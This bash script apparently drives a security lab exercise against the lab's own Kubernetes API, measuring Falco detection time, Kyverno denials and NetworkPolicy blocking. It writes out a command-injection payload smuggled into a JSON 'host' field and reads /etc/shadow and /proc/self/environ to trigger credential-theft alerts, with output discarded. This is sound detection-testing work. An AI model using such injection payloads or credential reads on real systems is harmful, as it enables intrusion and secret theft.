#!/usr/bin/env bash
# make attack RUN=<id>: stages 1 to 3 of the incident against THIS lab's own API in its own kind cluster.
#   0  Falco warm-up canary (never inside the measured window)
#   1  shell through the v1 /diag injection            -> Falco alerts, MTTD = first one at/after the stage-1 start
#   2  unsigned and privileged pod in lab               -> Kyverno denial texts
#   3  outbound from the app, before and after the NetworkPolicy, plus the policy's own checks
# Marks go through scripts/timeline.py. Small summaries land in evidence/<run>/ (committed); the full raw
# responses go to evidence/<run>/raw/ (gitignored). Nothing here prints or stores DATABASE_URL or the DB password:
# the injected commands discard the output of every secret-adjacent read, and a final scrub fails the run if the
# password or a connection string is anywhere in evidence/<run>/.
# Not `set -e`: a denied create or a timeout is the expected result, so every exit code is checked by hand.
set -uo pipefail
root=$(cd "$(dirname "$0")/.." && pwd)
export KUBECONFIG=$root/.kube/config PATH=$root/.bin:$PATH
CTX=kind-incident-lab
HOST_REG=localhost:5001   # from the host
REG=kind-registry:5000    # inside the cluster
TL=$root/scripts/timeline.py

run=${1:-}
[[ $run =~ ^[A-Za-z0-9][A-Za-z0-9._-]*$ ]] || { echo "usage: attack.sh <run-id>   (letters, digits, . _ -)" >&2; exit 2; }
ctx=$(kubectl config current-context 2>/dev/null || true)
[ "$ctx" = "$CTX" ] || { echo "attack refused: kube context is '${ctx:-none}', expected '$CTX'" >&2; exit 2; }

ev=$root/evidence/$run
[ ! -e "$ev/timeline.jsonl" ] || { echo "attack refused: evidence/$run already has a timeline; pick a new run id" >&2; exit 2; }
mkdir -p "$ev/raw"

fail=0
die() { echo "attack FAIL: $*" >&2; exit 1; }
note() { echo "$*"; }
mark() { python3 "$TL" mark "$run" "$1" "$2" || die "timeline mark $1 $2"; }  # prints the mark time

image=$(kubectl -n lab get deploy api -o jsonpath='{.spec.template.spec.containers[0].image}' 2>/dev/null)
case "$image" in *@sha256:*) ;; *) die "deploy/api in lab is not a digest image ($image). Run make up." ;; esac
kubectl -n lab get netpol >/dev/null 2>&1 || die "cannot read lab (run make up)"

stage3_started=
pf=; tmp=$(mktemp -d)
NETPOL=$root/deploy/networkpolicy.yaml
cleanup() {
  local rc=$?
  [ -z "$pf" ] || kill "$pf" 2>/dev/null
  # Never leave the app unprotected if the run dies between removing and re-applying the policy. A failed restore
  # is loud and forces a non-zero exit. This covers normal exit, die and SIGINT/SIGTERM; SIGKILL cannot be trapped,
  # so after a kill -9 run `make netpol` by hand.
  if [ -n "$stage3_started" ] && ! kubectl apply -f "$NETPOL" >/dev/null 2>"$tmp/restore.err"; then
    echo "attack FATAL: could not re-apply deploy/networkpolicy.yaml, namespace lab may have NO default-deny. Run: make netpol" >&2
    cat "$tmp/restore.err" >&2
    rc=1
  fi
  kubectl delete ns lab-other --ignore-not-found --wait=false >/dev/null 2>&1
  kubectl -n lab delete pod -l lab-demo=true --ignore-not-found --wait=false >/dev/null 2>&1
  rm -rf "$tmp"
  exit "$rc"
}
trap cleanup EXIT

# --- reach the API from the host (port-forward: bypasses NetworkPolicy, fine for the attacker-side calls) ---
kubectl -n lab port-forward svc/api :8080 >"$tmp/pf.log" 2>&1 &
pf=$!
port=
for _ in $(seq 30); do
  port=$(sed -n 's/^Forwarding from 127\.0\.0\.1:\([0-9]*\) ->.*/\1/p' "$tmp/pf.log" | head -n1)
  [ -z "$port" ] || break
  kill -0 "$pf" 2>/dev/null || die "port-forward to svc/api failed: $(tr '\n' ' ' <"$tmp/pf.log")"
  sleep 1
done
[ -n "$port" ] || die "port-forward never became ready"
url=http://127.0.0.1:$port

# diag <shell fragment>: the /diag injection. Prints the response body. The fragment must contain no quote or backslash.
diag() { curl -sS --max-time 25 -H 'Content-Type: application/json' -d "{\"host\":\"localhost; $1\"}" "$url/diag"; }
# Lab-rule alerts Sidekick logged since an absolute RFC3339 time, as bare JSON payloads (one per line). Each gets
# "_received": the log line's own timestamp, so timeline.py can compare it with the Falco event time.
alerts_since() {
  kubectl -n falco logs deploy/falco-falcosidekick --timestamps --since-time="$1" 2>/dev/null \
    | grep -F "Falco's payload : " \
    | sed -E "s/^([^ ]+) .*Falco's payload : (\{.*)\}\$/\2,\"_received\":\"\1\"}/" | grep -F '"rule":"Lab API'
}
now() { date -u +%Y-%m-%dT%H:%M:%S.%3NZ; }

# --- stage 0: warm-up. Falco takes 5 to 40 s after a restart to alert on an already-running pod. A canary
# (harmless sh, output discarded) repeats until a lab alert shows up; only then is stage 1 started, so the
# measured MTTD never includes the warm-up. ---
note "== stage 0: Falco warm-up canary"
mark 0 warmup-start >/dev/null
w0=$(now); warm=
for i in $(seq 13); do
  diag "true" >/dev/null 2>&1
  sleep 5
  if [ -n "$(alerts_since "$w0")" ]; then warm=$((i * 5)); break; fi
done
[ -n "$warm" ] || die "no lab-rule alert within 65 s of canary; Falco is not alerting (make falco, make events)"
note "   first canary alert after ~${warm}s"
sleep 3 # let trailing canary alerts land before the start mark
mark 0 warmup-done >/dev/null

# --- stage 1 ---
note "== stage 1: shell through /diag"
s1=$(mark 1 start)  # the mark's own timestamp: --since-time below starts exactly at the stage-1 start
# id: proof of execution. The two reads are the credential-theft behaviour Falco should flag; their output (the
# process environment holds DATABASE_URL) is thrown away inside the pod, so it never reaches the response or this repo.
diag "id; cat /etc/shadow >/dev/null 2>&1; cat /proc/self/environ >/dev/null 2>&1" >"$ev/raw/stage1-response.json" 2>"$ev/raw/stage1-curl.err"
grep -q 'uid=65532' "$ev/raw/stage1-response.json" || die "injection did not run (is the v1 image deployed?): $(head -c 200 "$ev/raw/stage1-response.json")"
note "   shell obtained: $(grep -o 'uid=[0-9]* gid=[0-9]*' "$ev/raw/stage1-response.json" | head -n1)"
mark 1 end >/dev/null

# --- stage 2: Kyverno. Same checks as make demo-admission, reduced to the two the spec names. ---
note "== stage 2: unsigned and privileged pod"
mark 2 start >/dev/null
printf 'FROM %s/busybox:1.37\nLABEL lab.demo=unsigned\n' "$HOST_REG" >"$tmp/Dockerfile"
docker build --provenance=false --sbom=false -q -t $HOST_REG/lab/unsigned:demo "$tmp" >/dev/null || die "build of the unsigned image"
out=$(docker push $HOST_REG/lab/unsigned:demo) || die "push of the unsigned image"
ud=$(echo "$out" | sed -n 's/.*digest: \(sha256:[0-9a-f]\{64\}\).*/\1/p' | tail -n1)
[ -n "$ud" ] || die "no digest for the unsigned image"
SEC='"runAsNonRoot":true,"runAsUser":65532,"allowPrivilegeEscalation":false,"readOnlyRootFilesystem":true,"capabilities":{"drop":["ALL"]},"seccompProfile":{"type":"RuntimeDefault"}'
PRIV='"runAsNonRoot":true,"runAsUser":65532,"allowPrivilegeEscalation":true,"privileged":true,"readOnlyRootFilesystem":true,"capabilities":{"drop":["ALL"]},"seccompProfile":{"type":"RuntimeDefault"}'
pod() { # name image securityContext
  printf '{"apiVersion":"v1","kind":"Pod","metadata":{"name":"%s","namespace":"lab","labels":{"lab-demo":"true"}},"spec":{"restartPolicy":"Never","automountServiceAccountToken":false,"containers":[{"name":"c","image":"%s","command":["sleep","60"],"securityContext":{%s},"resources":{"limits":{"cpu":"100m","memory":"64Mi"}}}]}}' "$1" "$2" "$3"
}
denied() { # name file expected-fragment image securityContext
  local o rc
  o=$(pod "$1" "$4" "$5" | kubectl create -f - 2>&1); rc=$?
  if [ $rc -eq 0 ]; then echo "   FAIL $1 was ADMITTED"; fail=1; return; fi
  if ! grep -qF -- "$3" <<<"$o"; then echo "   FAIL $1 denied for another reason: $(echo "$o" | head -c 300)"; fail=1; return; fi
  echo "$o" | tr '\n' ' ' | sed 's/.*denied the request: //' | cut -c1-400 >"$ev/$2"
  echo "   ok   $1 denied: $(cat "$ev/$2")"
}
denied attack-unsigned kyverno-unsigned.txt "image is not signed by the lab cosign key" "$REG/lab/unsigned@$ud" "$SEC"
denied attack-privileged kyverno-privileged.txt "privileged containers are not allowed in lab" "$image" "$PRIV"
mark 2 end >/dev/null

# --- stage 3: NetworkPolicy ---
note "== stage 3: outbound from the app, before and after the policy"
mark 3 start >/dev/null
stage3_started=1
kubectl apply -f "$root/deploy/test-client.yaml" >/dev/null || die "apply test client"
kubectl -n lab-client wait --for=condition=Ready pod/client --timeout=90s >/dev/null || die "lab-client/client never Ready"
s3=$ev/stage3.txt; : >"$s3"
rec() { echo "$*" | tee -a "$s3"; }

# Target: the lab registry on the kind network. Not the app's DNS or Postgres, so a correct policy must block it.
OUT="wget -q -T 4 -O- http://$REG/v2/ 2>&1; echo rc=\$?"
oneline() { tr '\n' ' ' | sed 's/  */ /g; s/ $//'; }

# Restart counts before anything changes, so "pods stayed healthy under the policy" means no new restarts.
restarts() { kubectl -n lab get pod -l app="$1" -o jsonpath='{.items[0].status.containerStatuses[0].restartCount}'; }
r0_api=$(restarts api); r0_pg=$(restarts postgres)
[[ $r0_api =~ ^[0-9]+$ && $r0_pg =~ ^[0-9]+$ ]] || die "cannot read restart counts (api=$r0_api postgres=$r0_pg)"
# pgprobe: nc to Postgres from lab-client; prints "rc=<n> ms=<elapsed>" measured on the host (includes exec overhead,
# so an immediate refusal or DNS failure is far below 3 s, a real timeout is not).
pgprobe() {
  local t0 t1 o
  t0=$(date +%s%3N); o=$(kubectl -n lab-client exec client -- sh -c "nc -z -w 3 postgres.lab 5432 2>&1; echo rc=\$?" 2>&1 | tr '\n' ' ' | sed 's/ $//'); t1=$(date +%s%3N)
  echo "$o ms=$((t1 - t0))"
}

kubectl delete -f "$NETPOL" --ignore-not-found >/dev/null || die "remove policy"
sleep 5
[ -z "$(kubectl -n lab get netpol -o name)" ] || die "policy still present before the BEFORE check"
b=$(diag "$OUT" | oneline)
echo "$b" >"$ev/raw/stage3-before.json"
grep -q 'rc=0' <<<"$b" || die "BEFORE the policy the outbound connection should work, got: $b"
rec "before policy: api pod -> http://$REG/v2/ WORKS   [$b]"
pc=$(pgprobe)
grep -q 'rc=0' <<<"$pc" || die "control: BEFORE the policy lab-client should reach postgres.lab:5432, got: $pc"
rec "before policy: lab-client pod -> postgres.lab:5432 WORKS (control) [$pc]"

kubectl apply -f "$NETPOL" >/dev/null || die "apply policy"
sleep 8
a=$(diag "$OUT" | oneline)
echo "$a" >"$ev/raw/stage3-after.json"
if grep -q 'rc=0' <<<"$a" || ! grep -q 'rc=1' <<<"$a"; then die "AFTER the policy the outbound connection should time out, got: $a"; fi
grep -qi 'timed out' <<<"$a" || die "AFTER the policy expected a timeout (not a refusal), got: $a"
rec "after policy:  api pod -> http://$REG/v2/ TIMED OUT   [$a]"

# Normal traffic under default-deny, from INSIDE the cluster (port-forward bypasses policy and proves nothing here).
cw() { kubectl -n "$1" exec "$2" -- sh -c "$3" 2>&1; }
r=$(cw lab-client client "wget -S -q -T 6 -O /dev/null http://api.lab:8080/readyz" | oneline)
grep -q 'HTTP/1.[01] 200' <<<"$r" || { rec "FAIL lab-client -> api /readyz: $r"; fail=1; }
[ "$fail" -ne 0 ] || rec "under policy: lab-client pod -> api.lab:8080/readyz: 200 (reaches the API, and the API reaches Postgres)"
acc=$(cw lab-client client "wget -q -T 6 -O- --header 'Content-Type: application/json' --post-data '{\"owner\":\"np-check\",\"opening\":10}' http://api.lab:8080/accounts")
grep -q '"id"' <<<"$acc" || { rec "FAIL lab-client -> POST /accounts: $acc"; fail=1; }
rec "under policy: lab-client pod -> POST /accounts: created (API to Postgres write works)"
c=$(pgprobe)
ms=${c##*ms=}
if grep -q 'rc=1' <<<"$c" && [ "$ms" -ge 2900 ]; then
  rec "under policy: lab-client pod -> postgres.lab:5432: blocked by TIMEOUT, not a refusal [$c]"
else
  rec "FAIL lab-client -> postgres.lab:5432 was not a clean timeout (rc=1 and >= 2.9 s expected): $c"; fail=1
fi

kubectl create ns lab-other --dry-run=client -o yaml | kubectl apply -f - >/dev/null
kubectl -n lab-other run other --image=$REG/busybox:1.37 --restart=Never --command -- sleep 300 >/dev/null || die "start pod in lab-other"
kubectl -n lab-other wait --for=condition=Ready pod/other --timeout=90s >/dev/null || die "lab-other/other never Ready"
o=$(cw lab-other other "wget -q -T 4 -O- http://api.lab:8080/healthz; echo rc=\$?" | oneline)
grep -qi 'timed out' <<<"$o" && grep -q 'rc=1' <<<"$o" || { rec "FAIL lab-other reached the API or failed another way: $o"; fail=1; }
rec "under policy: unrelated namespace lab-other -> api.lab:8080/healthz: blocked [$o]"
h=$(cw lab-client client "wget -q -T 6 -O- http://api.lab:8080/healthz; echo rc=\$?" | oneline)
grep -q 'rc=0' <<<"$h" || { rec "FAIL control: lab-client -> /healthz: $h"; fail=1; }

# Kubelet probes under default-deny: failureThreshold is 3 x 5 s on readiness, so wait past it and require the
# pods to be Ready, restart counts not increased, and /readyz still 200. If not, the policy is wrong; fix it, do not
# weaken it. Only the API uses httpGet probes (kubelet to pod IP, the traffic default-deny could break); Postgres
# probes are exec, which a NetworkPolicy cannot affect, so Postgres here only proves it did not fall over.
sleep 25
for app in api postgres; do
  st=$(kubectl -n lab get pod -l app=$app -o jsonpath='{range .items[*]}{.metadata.name} ready={.status.containerStatuses[0].ready}{"\n"}{end}')
  grep -q 'ready=true' <<<"$st" && ! grep -q 'ready=false' <<<"$st" || { rec "FAIL $app pod not Ready under the policy: $st"; fail=1; }
  now_r=$(restarts $app); before=$r0_api; [ "$app" = postgres ] && before=$r0_pg
  if [ "$now_r" -gt "$before" ]; then rec "FAIL $app restarted during the run: restarts $before -> $now_r"; fail=1; fi
  note_pre=; [ "$before" -eq 0 ] || note_pre=" (restarts=$before were there before this run began; none added)"
  rec "under policy: pod $st restarts: before run=$before, after=$now_r$note_pre"
done
r=$(cw lab-client client "wget -S -q -T 6 -O /dev/null http://api.lab:8080/readyz" | oneline)
grep -q 'HTTP/1.[01] 200' <<<"$r" || { rec "FAIL /readyz after the probe window: $r"; fail=1; }
rec "under policy, 25 s later: /readyz still 200"
mark 3 end >/dev/null

# --- evidence ---
note "== evidence"
alerts_since "$s1" >"$ev/raw/falco-all.jsonl"
# Committed copy: 64-hex image digests (container_image_tag) become <digest>. They are public, not secrets, but
# they trip gitleaks generic-api-key. Full lines stay in raw/ (gitignored).
sed -E 's/[0-9a-f]{64}/<digest>/g' "$ev/raw/falco-all.jsonl" >"$ev/falco.jsonl"
# The scrub removes the running image digest from the alerts; image.txt keeps "the signed digest ran" provable.
echo "$image" >"$ev/image.txt"
[ -s "$ev/falco.jsonl" ] || { echo "   FAIL no lab-rule alert at or after the stage-1 start ($s1)"; fail=1; }
# Earliest by EVENT time (Sidekick log order is not event order); timeline.py decides, same rule as MTTD.
python3 "$TL" first-alert "$run" >"$ev/first-alert.json" || { echo "   FAIL no counted alert for first-alert.json"; fail=1; }
echo "   falco alerts since stage-1 start ($s1): $(grep -c . "$ev/falco.jsonl")  rules: $(sed -n 's/.*"rule":"\([^"]*\)".*/\1/p' "$ev/falco.jsonl" | sort | uniq -c | tr '\n' ';')"

# Scrub: the DB password and any connection string must be nowhere under evidence/<run>/.
if [ -s "$root/.env" ]; then
  sed -n 's/^DB_PASSWORD=//p' "$root/.env" | head -n1 | tr -d '\n' >"$tmp/pw"
  if [ -s "$tmp/pw" ] && grep -rqFf "$tmp/pw" "$ev"; then echo "   FAIL scrub: the DB password is in evidence/$run" >&2; fail=1; fi
fi
if grep -rqiE 'postgres(ql)?://|DATABASE_URL=' "$ev"; then echo "   FAIL scrub: a connection string is in evidence/$run" >&2; fail=1; fi
[ "$fail" -ne 0 ] || echo "   scrub ok: no password or connection string in evidence/$run"

echo "== report"
python3 "$TL" report "$run" --require-detected || { echo "   FAIL report: MTTD not detected or timeline unusable" >&2; fail=1; }
[ "$fail" -eq 0 ] && echo "attack ok (run $run)" || echo "attack FAIL (run $run)" >&2
exit $fail
